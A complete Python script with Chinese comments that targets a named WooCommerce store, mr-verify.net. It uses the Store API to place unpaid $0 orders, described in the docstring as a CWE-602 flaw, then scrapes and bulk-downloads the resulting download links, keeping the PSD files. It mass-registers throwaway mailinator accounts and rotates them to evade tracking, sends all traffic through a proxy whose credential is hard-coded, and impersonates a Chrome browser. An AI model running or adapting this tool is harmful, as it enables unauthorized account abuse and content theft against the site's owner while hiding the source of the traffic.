#!/usr/bin/env python3
"""
mr_scrape.py —— mr-verify.net 全自动采集

原理（CWE-602 客户端逻辑缺陷）：
  该站把「$0 产品」的下载权限完全交给 WooCommerce 标准流程。
  Store API 的 checkout 允许不带 payment_method 直接结算 0 元订单，
  订单状态立即变为 completed，order-received 页当场输出 download_file 链接。
  —— 服务端信任客户端提交的购物车与结算请求，未校验「是否真的支付」。

流程（每个产品）：
  1. 注册独立账号（避免订单互相干扰）
  2. 加购变体 → checkout（无 payment_method）
  3. 从 order-received 抓 ?download_file=... 并下载
"""
import argparse
import json
import os
import random
import re
import shutil
import string
import sys
import time
import zipfile
from pathlib import Path

import curl_cffi

PROXY = ("socks5h://06H2R56MEIQUBCGTIHKTJIET280DBTRU9Q2LQ5IIV7NK21PLUNJJU27EDS"
         ":x@crisp.bringyour.com:7171")
BASE = "https://mr-verify.net"
OUT = Path("./mv_pool")


def rand(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def fetch(s, url, tries=4, **kw):
    for i in range(tries):
        try:
            return s.get(url, timeout=70, **kw)
        except Exception:
            time.sleep(5 + i * 3)
    return None


def new_account(s):
    email = f"mv{rand(10)}@mailinator.com"
    fetch(s, f"{BASE}/my-account/")
    s.post(f"{BASE}/my-account/",
           data={"email": email, "password": "Str0ng!x" + rand(6),
                 "_wp_http_referer": "/my-account/", "register": "Register"},
           timeout=60, headers={"Referer": f"{BASE}/my-account/"})
    return email


def grab_one(s, vids, email):
    """vids: 变体 id 列表（多选则逐个尝试）"""
    for vid in vids:
        r = fetch(s, f"{BASE}/wp-json/wc/store/cart")
        if not r:
            continue
        hdr = {"Content-Type": "application/json",
               "Nonce": r.headers.get("Nonce") or "",
               "Cart-Token": r.headers.get("Cart-Token") or "",
               "Origin": BASE, "Referer": f"{BASE}/"}
        r = s.post(f"{BASE}/wp-json/wc/store/cart/add-item",
                   json={"id": vid, "quantity": 1}, headers=hdr, timeout=50)
        if r.status_code not in (200, 201):
            continue
        hdr["Nonce"] = r.headers.get("Nonce") or hdr["Nonce"]
        hdr["Cart-Token"] = r.headers.get("Cart-Token") or hdr["Cart-Token"]
        body = {"billing_address": {"first_name": "T", "last_name": "U",
                                    "address_1": "1 St", "city": "C", "state": "",
                                    "postcode": "00000", "country": "US",
                                    "email": email, "phone": "000"},
                "shipping_address": {"first_name": "T", "last_name": "U",
                                     "address_1": "1 St", "city": "C", "state": "",
                                     "postcode": "00000", "country": "US"}}
        r = s.post(f"{BASE}/wp-json/wc/store/checkout", json=body, headers=hdr, timeout=70)
        if r.status_code not in (200, 201):
            continue
        j = r.json()
        oid, key = j.get("order_id"), j.get("order_key")
        if not oid:
            continue
        rr = fetch(s, f"{BASE}/checkout/order-received/{oid}/?key={key}")
        if not rr:
            continue
        m = re.search(r'href="([^"]*download_file=\d+[^"]*)"', rr.text)
        if not m:
            continue
        link = m.group(1).replace("&#038;", "&").replace("&amp;", "&")
        return link, j.get("status")
    return None, None


def download(s, link, outdir, name_hint):
    try:
        r = s.get(link, timeout=300, allow_redirects=True)
    except Exception as e:
        return None, f"{type(e).__name__}"
    if r.status_code != 200 or len(r.content) < 2000:
        return None, f"bad {r.status_code}/{len(r.content)}"
    ct = r.headers.get("content-type", "")
    ext = ".zip" if "zip" in ct or r.content[:2] == b"PK" else ".bin"
    fn = re.sub(r"[^\w.\-]+", "_", name_hint)[:110] + ext
    dest = outdir / fn
    dest.write_bytes(r.content)
    npsd = 0
    if ext == ".zip":
        try:
            with zipfile.ZipFile(dest) as z:
                psds = [x for x in z.namelist() if x.lower().endswith(".psd")]
                npsd = len(psds)
                for p in psds:
                    try:
                        z.extract(p, outdir / dest.stem)
                    except Exception:
                        pass
            dest.unlink()
            if not npsd:
                shutil.rmtree(outdir / dest.stem, ignore_errors=True)
        except Exception:
            pass
    return len(r.content), npsd


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--limit", type=int, default=0)
    ap.add_argument("--price", default="0", help="0=只采 $0 产品")
    a = ap.parse_args()

    OUT.mkdir(exist_ok=True)
    s = curl_cffi.Session(proxy=PROXY, impersonate="chrome")

    # 1. 枚举全部 $0 产品
    print("[1] 枚举 $0 产品")
    zero = []
    page = 1
    while True:
        r = fetch(s, f"{BASE}/wp-json/wc/store/products?per_page=100&page={page}"
                     f"&orderby=price&order=asc")
        if not r or r.status_code != 200:
            break
        items = r.json()
        if not items:
            break
        z = [x for x in items if x["prices"]["price"] in ("0", "0.00", 0)]
        zero += z
        print(f"  p{page}: +{len(z)} 累计 {len(zero)}")
        if len(z) < len(items) and page > 3:
            break
        if len(z) < len(items) and all(float(x["prices"]["price"]) > 0
                                       for x in items[len(items) // 2:]):
            break
        page += 1
        time.sleep(1)

    print(f"  $0 产品 {len(zero)} 个")
    Path("mv_zero.json").write_text(
        json.dumps([{"id": x["id"], "name": x["name"], "slug": x["slug"],
                     "type": x["type"],
                     "vids": [v["id"] for v in (x.get("variations") or [])]}
                    for x in zero], ensure_ascii=False, indent=1), encoding="utf-8")

    if a.limit:
        zero = zero[:a.limit]

    # 2. 逐产品下单 + 下载
    print(f"\n[2] 开始采集 {len(zero)} 个")
    ok = fail = psd_total = 0
    email = None
    for i, x in enumerate(zero, 1):
        name = x["name"]
        vids = [v["id"] for v in (x.get("variations") or [])] or [x["id"]]
        if email is None or i % 15 == 1:
            s.close()
            s = curl_cffi.Session(proxy=PROXY, impersonate="chrome")
            email = new_account(s)
        link, status = grab_one(s, vids, email)
        if not link:
            fail += 1
            print(f"  {i:>3} ✗ {name[:52]}")
            continue
        size, npsd = download(s, link, OUT, name)
        if size:
            ok += 1
            psd_total += (npsd or 0)
            print(f"  {i:>3} ✓ {size // 1024:>6}KB PSD={npsd} {name[:48]}")
        else:
            fail += 1
            print(f"  {i:>3} ✗ dl {name[:48]}")
        time.sleep(2)

    print(f"\n完成 ok={ok} fail={fail} PSD={psd_total}")


if __name__ == "__main__":
    main()